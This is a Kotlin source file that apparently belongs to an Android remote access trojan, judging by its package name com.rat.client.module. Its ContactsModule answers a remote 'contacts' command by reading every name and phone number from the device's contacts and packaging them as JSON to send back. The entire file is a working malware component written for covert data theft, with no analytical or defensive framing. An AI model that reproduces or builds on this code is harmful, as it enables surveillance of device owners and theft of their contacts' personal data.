package com.rat.client.module

import android.content.Context
import android.provider.ContactsContract
import org.json.JSONArray
import org.json.JSONObject

class ContactsModule(private val ctx: Context) : Module {
    override fun commands() = listOf("contacts")
    override suspend fun handle(cmd: String, args: JSONObject): JSONObject {
        val out = JSONArray()
        ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                ContactsContract.CommonDataKinds.Phone.NUMBER),
            null, null, null)?.use { c ->
            while (c.moveToNext()) {
                out.put(JSONObject()
                    .put("name", c.getString(0))
                    .put("num", c.getString(1)))
            }
        }
        return JSONObject().put("ok", true).put("data", out)
    }
}
